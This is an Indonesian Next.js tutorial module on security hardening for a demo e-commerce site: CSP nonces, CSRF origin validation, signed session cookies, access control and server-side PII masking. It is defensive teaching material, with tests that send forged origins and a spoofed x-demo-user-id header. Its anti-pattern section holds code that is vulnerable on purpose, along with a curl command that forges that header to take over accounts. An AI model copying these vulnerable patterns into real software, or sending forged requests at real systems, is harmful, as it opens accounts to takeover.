Berkas `src/app/layout.tsx` dan `src/app/page.tsx` menjadi shell App Router minimal untuk memverifikasi build Next.js 16.5 secara nyata, sedangkan `test/security-hardening.test.ts` mengunci seluruh kontrak keamanan penting termasuk penolakan downgrade skema `http://nusamarket.test` dan header palsu `x-demo-user-id`.

```tsx
// File: src/app/layout.tsx
import type { Metadata } from 'next';
import type { ReactNode } from 'react';

export const metadata: Metadata = {
  title: 'Modul 14 Next.js — Security CSP Nonce & UU PDP',
  description: 'CSP cryptographic nonce di proxy.ts, CSRF Origin check, dan UU PDP masking',
};

export default function RootLayout({ children }: { children: ReactNode }) {
  return (
    <html lang="id">
      <body>{children}</body>
    </html>
  );
}
```

```tsx
// File: src/app/page.tsx
export default function HomePage() {
  return (
    <main>
      <h1>NusaMarket · Security Hardening & UU PDP (M14)</h1>
      <p>CSP cryptographic nonce dinamis dan proteksi PII aktif.</p>
    </main>
  );
}
```

Berikut test suite Vitest 5 yang menguji skenario positif dan negatif utama secara deterministik:

```ts
// File: test/security-hardening.test.ts
import { NextRequest } from 'next/server';
import { afterEach, describe, expect, it, vi } from 'vitest';
import { POST } from '../src/app/api/v1/orders/route';
import {
  maskEmail,
  maskNik,
  resolveSessionSecret,
  SESSION_COOKIE_NAME,
  signSessionToken,
} from '../src/lib/security-policy';
import { proxy } from '../src/proxy';

afterEach(() => {
  vi.unstubAllEnvs();
});

describe('Modul 14 Next.js — CSP Nonce, CSRF Origin, ABAC & UU PDP', () => {
  it('membangkitkan CSP cryptographic nonce unik per request tanpa unsafe-inline pada script-src maupun style-src', () => {
    const r1 = proxy(new NextRequest('https://nusamarket.test/'));
    const r2 = proxy(new NextRequest('https://nusamarket.test/'));

    const n1 = r1.headers.get('x-nonce');
    const n2 = r2.headers.get('x-nonce');
    const csp = r1.headers.get('Content-Security-Policy') ?? '';

    expect(n1).toBeTruthy();
    expect(n1).not.toBe(n2);
    expect(csp).toContain(`script-src 'self' 'nonce-${n1}' 'strict-dynamic'`);
    expect(csp).toContain(`style-src 'self' 'nonce-${n1}'`);
    expect(csp).not.toContain("'unsafe-inline'");
  });

  it('gagal tertutup bila SESSION_SECRET kosong di luar development/test', () => {
    vi.stubEnv('NODE_ENV', 'production');
    vi.stubEnv('SESSION_SECRET', '');
    expect(() => resolveSessionSecret()).toThrow(/SESSION_SECRET/);
  });

  it('menolak skema origin yang berbeda (403 CSRF), header identitas palsu (401), dan menegakkan ABAC + masking UU PDP', async () => {
    const cust1Token = signSessionToken({
      userId: 'cust-1',
      role: 'CUSTOMER',
      exp: Date.now() + 60_000,
    });
    const cust2Token = signSessionToken({
      userId: 'cust-2',
      role: 'CUSTOMER',
      exp: Date.now() + 60_000,
    });

    const evilRes = await POST(
      new Request('https://nusamarket.test/api/v1/orders', {
        method: 'POST',
        headers: {
          origin: 'https://evil.example',
          cookie: `${SESSION_COOKIE_NAME}=${cust1Token}`,
        },
      }),
    );
    expect(evilRes.status).toBe(403);

    const wrongSchemeRes = await POST(
      new Request('https://nusamarket.test/api/v1/orders', {
        method: 'POST',
        headers: {
          origin: 'http://nusamarket.test',
          cookie: `${SESSION_COOKIE_NAME}=${cust1Token}`,
        },
      }),
    );
    expect(wrongSchemeRes.status).toBe(403);

    // Header x-demo-user-id tidak lagi dipercaya tanpa cookie sesi terverifikasi.
    const noCookieRes = await POST(
      new Request('https://nusamarket.test/api/v1/orders', {
        method: 'POST',
        headers: {
          origin: 'https://nusamarket.test',
          'x-demo-user-id': 'cust-1',
        },
      }),
    );
    expect(noCookieRes.status).toBe(401);

    const otherUserRes = await POST(
      new Request('https://nusamarket.test/api/v1/orders', {
        method: 'POST',
        headers: {
          origin: 'https://nusamarket.test',
          cookie: `${SESSION_COOKIE_NAME}=${cust2Token}`,
        },
      }),
    );
    expect(otherUserRes.status).toBe(403);

    const okRes = await POST(
      new Request('https://nusamarket.test/api/v1/orders', {
        method: 'POST',
        headers: {
          origin: 'https://nusamarket.test',
          cookie: `${SESSION_COOKIE_NAME}=${cust1Token}`,
        },
      }),
    );
    expect(okRes.status).toBe(200);
    const body = (await okRes.json()) as {
      customerEmailMasked: string;
      customerNikMasked: string;
    };
    expect(body.customerEmailMasked).toBe(maskEmail('rina.wijaya@nusamarket.test'));
    expect(body.customerNikMasked).toBe(maskNik('3273010101950001'));
  });
});
```

Perhatikan penggunaan `vi.unstubAllEnvs()` pada `afterEach`: ini menjaga agar stub `NODE_ENV = 'production'` tidak mencemari test lain yang bergantung pada nilai `NODE_ENV = 'test'`.

### Menjalankan dan menguji

Buka terminal PowerShell di dalam folder `kode/` modul ini, lalu jalankan instalasi dan test suite:

```powershell
Set-Location .\02-nextjs\bagian-3-production-ready\14-otorisasi-xss-csrf-hardening-dan-uu-pdp\kode
pnpm install
pnpm test
pwsh -NoProfile -File .\uji.ps1
```

Keluaran verifikasi lengkap `uji.ps1` (yang memeriksa Node.js >= 26, pnpm >= 10, `next build`, `tsc --noEmit`, `vitest run` di `kode/` serta `solusi/latihan-1..4`, header `File:`, UTF-8 BOM/NUL, `pnpm-lock.yaml`, serta keberadaan guard CSP nonce/CSRF/masking) terlihat seperti berikut:

```text
=== Menguji Modul 14 Next.js · Otorisasi, XSS/CSRF Hardening & UU PDP ===
LULUS  [1/7] Node.js v26.x.x dan pnpm 10.x.x
LULUS  [2/7] kode/ (next build, tsc --noEmit & vitest run)
LULUS  [3/7] solusi/latihan-1..4 (tsc --noEmit & vitest run)
LULUS  [4/7] Header File: di semua berkas kode dan solusi
LULUS  [5/7] Bebas UTF-8 BOM dan byte NUL
LULUS  [6/7] Struktur kode/, pnpm-lock.yaml & solusi/ lengkap
LULUS  [7/7] CSP Nonce, CSRF Origin Guard & UU PDP Masking terverifikasi
SEMUA LULUS (7/7 pemeriksaan Modul 14 Next.js).
```

---

## Konvensi & best practice production

Ketika kebijakan keamanan ini dibawa dari demo modul menuju sistem production seperti NusaMarket, jaga disiplin konvensi berikut secara konsisten di code review dan pipeline CI:

- **Mulai dari CSP `Report-Only` saat migrasi, lalu kunci ke enforcing.** Untuk aplikasi yang sebelumnya memakai `'unsafe-inline'`, luncurkan kebijakan nonce baru memakai header `Content-Security-Policy-Report-Only` dengan `report-to` selama 1–2 minggu guna menangkap style/script pihak ketiga yang terlewat sebelum beralih ke `Content-Security-Policy` penuh.
- **Pertahankan allowlist origin dari runtime environment.** Jangan hardcode `http://localhost:3000` atau `http://127.0.0.1:3000` di build production. Baca daftar origin resmi dari environment variable tervalidasi saat startup sehingga environment production hanya mengizinkan `https://nusamarket.test` (dan origin kanal resmi lain yang disetujui).
- **Lakukan proyeksi DTO eksplisit sebelum serialisasi.** Baik di Route Handler maupun di [Data Access Layer](../../../05-lampiran/glosarium.md#data-access-layer) bertanda `"server-only"`, petakan objek database internal menjadi objek DTO baru yang hanya memuat field yang memang dibutuhkan UI. Jangan mengembalikan objek hasil query ORM secara utuh.
- **Tetapkan atribut keamanan cookie sesi secara lengkap.** Di luar lingkungan HTTP lokal, cookie `nusamarket_session` wajib membawa `HttpOnly; Secure; SameSite=Lax; Path=/` serta rotasi `SESSION_SECRET` terjadwal melalui secret manager.
- **Sanitasi HTML editorial bila wajib memakai `dangerouslySetInnerHTML`.** Artikel review NusaMarket sebaiknya di-render sebagai Markdown/AST terstruktur ke elemen React. Jika HTML mentah dari CMS legacy tidak terhindarkan, sanitasi di server memakai library parser berbasis DOM seperti [DOMPurify](../../../05-lampiran/glosarium.md#dompurify) (atau kombinasi allowlist ketat + [Trusted Types](../../../05-lampiran/glosarium.md#trusted-types) di browser).
- **Uji jalur negatif pada setiap endpoint baru.** Dalam piramida pengujian (Vitest 5 untuk unit/route handler, MSW 3 untuk integrasi, dan Playwright untuk E2E browser), wajibkan minimal empat asersi untuk setiap mutasi sensitif: tanpa cookie (`401`), tanda tangan/exp tidak valid (`401`), origin asing/beda skema (`403`), dan user valid namun bukan pemilik (`403`).

> [!IMPORTANT]
> **Di production:** Gunakan proyeksi DTO eksplisit di Data Access Layer `"server-only"` (dan pertimbangkan API React `experimental_taintObjectReference` / `taintUniqueValue` bila tim ingin jaring pengaman tambahan) agar objek database mentah, secret HMAC, atau PII penuh tidak pernah terserialisasi ke payload RSC browser maupun log error. Selain itu, wajibkan pemeriksaan CI yang menggagalkan deployment bila `SESSION_SECRET` kosong atau header `Content-Security-Policy` memuat `'unsafe-inline'` maupun `'unsafe-eval'`.

---

## Kesalahan umum (anti-pattern)

### 1. Membandingkan hanya `parsed.host` saat validasi CSRF Origin

Banyak pengembang menulis validator CSRF yang tampak rapi namun melupakan skema (`http://` vs `https://`) sehingga rentan terhadap skenario downgrade skema atau ketidaksesuaian port bila salah memakai `hostname`.

```ts
// Salah: hanya memeriksa host, skema http:// ikut lolos
export function isAllowedOriginBuruk(request: Request, allowedHost: string): boolean {
  const origin = request.headers.get('origin');
  if (!origin) return false;
  return new URL(origin).host === allowedHost;
}
```

**Akibatnya:** Request dari `http://nusamarket.test` tetap diizinkan meskipun aplikasi resmi berjalan di `https://nusamarket.test`. Jika dipakai bersama `hostname` (bukan `origin`), layanan lain di port berbeda pada host lokal atau staging yang sama juga ikut dianggap sah.

```ts
// Benar: bandingkan parsed.origin lengkap (skema + host + port) dan tangani URL cacat
export function isAllowedOrigin(
  request: Request,
  allowedOrigins: readonly string[],
): boolean {
  const origin = request.headers.get('origin');
  if (!origin) return false;
  try {
    const parsed = new URL(origin);
    return allowedOrigins.includes(parsed.origin);
  } catch {
    return false;
  }
}
```

### 2. Mempercayai header identitas buatan client (`x-demo-user-id`)

Saat mempercepat pembuatan demo atau pengujian lokal, tim sering membaca ID pengguna langsung dari header HTTP kustom.

```ts
// Salah: header buatan client dianggap sumber identitas tepercaya
export async function POST(request: Request) {
  const userId = request.headers.get('x-demo-user-id');
  if (!userId) return new Response('Unauthorized', { status: 401 });
  // Lanjut membaca pesanan milik userId...
}
```

**Akibatnya:** Penyerang cukup mengirim `curl -X POST -H "Origin: https://nusamarket.test" -H "x-demo-user-id: cust-1"` untuk mengambil alih akun pelanggan mana pun tanpa memiliki sesi login maupun password.

```ts
// Benar: wajib verifikasi cookie sesi bertanda tangan HMAC dengan secret fail-closed
const token = extractCookieValue(request.headers.get('cookie'), SESSION_COOKIE_NAME);
const claims = verifySessionToken(token);
if (!claims) {
  return NextResponse.json({ error: 'Unauthorized: cookie sesi tidak valid.' }, { status: 401 });
}
```

### 3. Menganggap fallback secret hardcoded aman di production

Terkadang kode menyederhanakan pembacaan environment variable dengan operator `??` tanpa mengecek nilai `NODE_ENV`.

```ts
// Salah: aplikasi tetap menyala di production dengan secret yang diketahui publik
const secret = process.env.SESSION_SECRET ?? 'dev-secret-nusamarket';
```

**Akibatnya:** Bila tim DevOps lupa memasang `SESSION_SECRET` pada satu container production, server berjalan normal tanpa error, tetapi siapa pun yang membaca kode atau menebak string default dapat memalsukan cookie sesi `MERCHANT_ADMIN`.

```ts
// Benar: fail-closed di luar development dan test (seperti resolveSessionSecret di kode/)
if (nodeEnv === 'development' || nodeEnv === 'test') {
  return LOCAL_DEV_FALLBACK_SECRET;
}
throw new Error('SESSION_SECRET wajib dikonfigurasi di luar environment development/test.');
```

### 4. Masking PII hanya di komponen React client

Kesalahan ini sering lolos review visual karena tampilan di browser terlihat sudah disamarkan menjadi `************0001`.

```tsx
// Salah: NIK mentah tetap dikirim ke browser melalui props / respons API
export function OrderSummary({ customerNik }: { customerNik: string }) {
  const masked = `${'*'.repeat(customerNik.length - 4)}${customerNik.slice(-4)}`;
  return <span>{masked}</span>;
}
```

**Akibatnya:** Nilai NIK penuh tetap terkirim melalui jaringan, terbaca jelas pada tab Network browser, dan tertanam di dalam skrip payload RSC HTML (`__next_f`).

```ts
// Benar: masking dijalankan di server (Route Handler / DAL) sebelum respons dikirim
return NextResponse.json({
  id: SAMPLE_ORDER.id,
  totalIdr: SAMPLE_ORDER.totalIdr,
  customerEmailMasked: maskEmail(SAMPLE_ORDER.customerEmail),
  customerNikMasked: maskNik(SAMPLE_ORDER.customerNik),
});
```

> [!WARNING]
> **Jebakan:** Mengaktifkan `Access-Control-Allow-Origin: *`, menonaktifkan cek `Origin` pada Route Handler yang memakai cookie sesi, atau membiarkan `'unsafe-inline'` menempel pada `script-src` dan `style-src` di konfigurasi Nginx akan meruntuhkan perlindungan CSRF dan XSS sekaligus—meskipun seluruh validasi TypeScript dan unit test fungsional terlihat hijau.

---

## Di dunia nyata

Bayangkan skenario audit keamanan pra-peluncuran kampanye diskon besar di **NusaMarket**. Platform ini menggabungkan tiga beban yang saling bertolak belakang: halaman katalog produk yang SEO-critical, artikel editorial review dengan banyak embed dan format teks kaya, serta alur keranjang dan checkout QRIS sandbox yang memproses data pelanggan (email, nomor telepon, hingga NIK untuk kebutuhan faktur pajak tertentu). Domain utama berjalan di `https://nusamarket.test`, sementara situs kampanye terpisah berada di subdomain `https://promo.nusamarket.test`.

Pada audit awal sebelum migrasi dari konfigurasi Nginx legacy, tim menemukan tiga celah nyata yang kerap muncul di industri e-commerce:

1. **CSP statis di Nginx mengizinkan `'unsafe-inline'`.** Awalnya tim tidak ingin widget ulasan pihak ketiga rusak. Namun ketika tim security mencoba simulasi injeksi script di artikel review, payload langsung dieksekusi browser. Setelah CSP dipindahkan ke `src/proxy.ts` memakai cryptographic nonce untuk `script-src` dan `style-src`, payload injeksi langsung terblokir di console browser tanpa memutus script bundler resmi Next.js. Untuk dua widget pihak ketiga yang masih memakai atribut style inline, tim memantau laporan `Report-Only` lalu menggantinya dengan stylesheet statis ber-class yang selaras dengan design system NusaMarket.
2. **Subdomain kampanye dan request HTTP downgrade lolos validasi host.** Versi lama endpoint order hanya mencocokkan hostname tanpa skema. Setelah dipindahkan ke `isAllowedOrigin(request, ALLOWED_ORIGINS)` berbasis `parsed.origin` lengkap, hanya origin `https://nusamarket.test` yang diterima di production; request dari `http://nusamarket.test` maupun `https://promo.nusamarket.test` otomatis mendapat `403`.
3. **Tiket operasional keluhan pelanggan hampir membocorkan data pribadi.** Endpoint lama mengembalikan seluruh baris order termasuk NIK utuh dan hanya mengandalkan CSS/komponen React untuk menutupinya dengan tanda bintang. Setelah proyeksi DTO dan masking dijalankan di server, respons `POST /api/v1/orders` hanya mengirim `customerEmailMasked` (`ri***@nusamarket.test`), `customerNikMasked` (`************0001`), dan integer `totalIdr` (`170000`, ditampilkan di UI via `Intl.NumberFormat('id-ID', ...)`). Pada saat yang sama, tim hukum dan keamanan melengkapi sisi non-frontend: pencatatan persetujuan pemrosesan, enkripsi database, retensi otomatis, dan prosedur respons insiden sesuai [UU No. 27 Tahun 2022](https://peraturan.bpk.go.id/Details/229798/uu-no-27-tahun-2022).

---

## Latihan

Keempat latihan berikut terhubung langsung dengan subfolder `./solusi/latihan-1/` hingga `./solusi/latihan-4/`. Kerjakan secara berurutan, lalu cocokkan hasil Anda dengan test Vitest masing-masing.

1. **[Dasar] Latihan 1 — Builder CSP Nonce Ketat (`solusi/latihan-1`)**  
   Implementasikan `buildStrictNonceCsp(nonce)` pada `src/csp-builder.ts` yang menolak nilai nonce kosong/spasi dan menghasilkan string header `Content-Security-Policy` berbasis cryptographic nonce untuk `script-src` tanpa `'unsafe-inline'`, lengkap dengan `object-src 'none'` dan `frame-ancestors 'none'`. Sebagai pengembangan opsional, coba tambahkan juga `style-src 'self' 'nonce-${nonce}'` agar setara dengan `kode/src/lib/security-policy.ts`.
   - *Kriteria selesai:* `pnpm test` dan `pnpm run typecheck` di `solusi/latihan-1` lulus; test memastikan output mengandung `'nonce-abc123'`, tidak mengandung `unsafe-inline`, dan fungsi melempar `Error` ketika diberi string kosong.

2. **[Menengah] Latihan 2 — Validator `Origin` & `Sec-Fetch-Site` (`solusi/latihan-2`)**  
   Implementasikan `verifyMutationOrigin(originHeader, secFetchSite, allowedHost)` pada `src/csrf-origin.ts` yang langsung menolak request dengan `Sec-Fetch-Site: cross-site` atau header `Origin` kosong/cacat. Perhatikan perbedaan penting dibanding implementasi produksi: `solusi/latihan-2/src/csrf-origin.ts` masih membandingkan `new URL(originHeader).host === allowedHost` sebagai latihan dasar parsing URL. Bandingkan perilaku tersebut dengan `isAllowedOrigin(request, allowedOrigins)` di `kode/src/lib/security-policy.ts` yang membandingkan **`parsed.origin` lengkap** (skema + host + port) agar skema downgrade `http://` ikut tertolak.
   - *Kriteria selesai:* `pnpm test` dan `pnpm run typecheck` di `solusi/latihan-2` lulus (`same-origin` diterima, `cross-site` ditolak), dan Anda mampu menjelaskan satu kasus input (`http://nusamarket.test`) yang lolos di `.host` tetapi tertolak di `parsed.origin`.

3. **[Menengah] Latihan 3 — RBAC/ABAC & Masking PII UU PDP (`solusi/latihan-3`)**  
   Implementasikan `canReadInvoice(actor, ownerId)` dan `maskCustomerNik(nik)` pada `src/abac-pdp.ts` sehingga akses lintas-user ditolak untuk `CUSTOMER`, diizinkan untuk `MERCHANT_ADMIN`, dan NIK 16 digit disamarkan menjadi 12 tanda bintang diikuti 4 digit terakhir (sementara string pendek `<= 4` karakter dikembalikan sebagai `'****'`).
   - *Kriteria selesai:* `pnpm test` dan `pnpm run typecheck` di `solusi/latihan-3` lulus; `canReadInvoice({ id: 'u-1', role: 'CUSTOMER' }, 'u-2')` bernilai `false`, `MERCHANT_ADMIN` bernilai `true`, dan `maskCustomerNik('3273010101950001')` mengembalikan `'************0001'`.

4. **[Tantangan] Latihan 4 — Auditor Header CSP Nginx Legacy (`solusi/latihan-4`)**  
   Implementasikan `auditStaticCspHeader(cspHeader)` pada `src/legacy-csp-audit.ts` yang memindai string header CSP statis warisan Nginx dan mengembalikan daftar temuan actionable ketika mendeteksi `'unsafe-inline'` (mengarahkan migrasi ke nonce di `src/proxy.ts`) maupun `'unsafe-eval'` (mengarahkan penghapusan dari `script-src`). Sebagai tantangan lanjutan, perluas auditor lokal Anda untuk menandai wildcard `*` atau ketiadaan `frame-ancestors`.
   - *Kriteria selesai:* `pnpm test` dan `pnpm run typecheck` di `solusi/latihan-4` lulus; input `"script-src 'self' 'unsafe-inline' 'unsafe-eval'"` mengembalikan array berisi 2 peringatan spesifik.

---

## Ringkasan

- `src/proxy.ts` membangkitkan cryptographic nonce unik di setiap request dan memasangnya lewat `buildCspHeader(nonce)` pada `script-src` **dan** `style-src` tanpa `'unsafe-inline'`, sedangkan security headers statis (`nosniff`, `Referrer-Policy`, `X-Frame-Options`, `Permissions-Policy`) tetap berada di `next.config.ts`.
- Menutup `'unsafe-inline'` pada `style-src` mencegah injeksi gaya dan CSS exfiltration, tetapi memiliki trade-off terhadap widget pihak ketiga yang menyuntikkan inline style dinamis serta strategi caching HTML publik di CDN.
- Validasi CSRF pada Route Handler mutasi wajib membandingkan **`parsed.origin` lengkap** (skema + host + port) terhadap allowlist origin eksplisit melalui `isAllowedOrigin(request, allowedOrigins)`—bukan hanya `parsed.host`—agar request lintas skema atau lintas port tertolak dengan `403`.
- Endpoint `POST /api/v1/orders` tidak mempercayai header `x-demo-user-id` dari client; identitas aktor hanya berasal dari cookie sesi bertanda tangan HMAC-SHA256 `nusamarket_session` yang diverifikasi dengan `timingSafeEqual` dan `resolveSessionSecret()` yang fail-closed di luar `development`/`test`.
- Pisahkan autentikasi (`401` ketika cookie tidak ada/tidak valid/kedaluwarsa) dari otorisasi RBAC/ABAC (`403` ketika peran atau `ownerId` tidak cocok dengan resource yang diakses).
- Jalankan masking email dan NIK di server sebelum serialisasi respons agar PII penuh tidak bocor lewat tab Network maupun payload RSC, dan perlakukan nilai transaksi Rupiah sebagai integer yang diformat via `Intl.NumberFormat('id-ID', ...)` di lapisan tampilan.
- Masking PII adalah langkah teknis minimalisasi data yang penting, tetapi **tidak otomatis** memenuhi seluruh kewajiban hukum [UU No. 27 Tahun 2022 (UU PDP)](https://peraturan.bpk.go.id/Details/229798/uu-no-27-tahun-2022).

---

## Referensi resmi

- [Next.js Docs — Content Security Policy (CSP)](https://nextjs.org/docs/app/guides/content-security-policy)
- [Next.js Docs — `proxy.ts` File Convention](https://nextjs.org/docs/app/api-reference/file-conventions/proxy)
- [Next.js Docs — Data Security & Server Actions](https://nextjs.org/docs/app/guides/data-security)
- [MDN Web Docs — Content Security Policy (CSP)](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CSP)
- [OWASP Cross-Site Request Forgery Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html)
- [OWASP Authorization Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Authorization_Cheat_Sheet.html)
- [UU No. 27 Tahun 2022 tentang Pelindungan Data Pribadi (JDIH BPK RI)](https://peraturan.bpk.go.id/Details/229798/uu-no-27-tahun-2022)
- [Vitest Documentation](https://vitest.dev/guide/)

---

## Checkpoint capstone

- [x] `src/proxy.ts` menyuntikkan header `Content-Security-Policy` cryptographic nonce dinamis pada `script-src` dan `style-src` tanpa `'unsafe-inline'`, `POST /api/v1/orders` memvalidasi `parsed.origin` lengkap serta cookie HMAC fail-closed tanpa mempercayai `x-demo-user-id`, dan respons menerapkan masking PII UU PDP pada [Capstone NusaMarket Milestone M3](../../capstone-nusamarket/README.md).
- [ ] Meninjau kewajiban non-frontend UU PDP (persetujuan pemrosesan, kebijakan retensi, dan rencana notifikasi insiden) bersama tim backend dan legal sebelum rilis production NusaMarket.

---

← [13 · Autentikasi & manajemen sesi browser](../13-autentikasi-dan-manajemen-sesi-browser/README.md) · [Bagian III](../README.md) · [Silabus](../../../SILABUS.md) · [15 · Testing piramida: unit, komponen & integrasi](../15-testing-piramida-unit-komponen-dan-integrasi/README.md) →
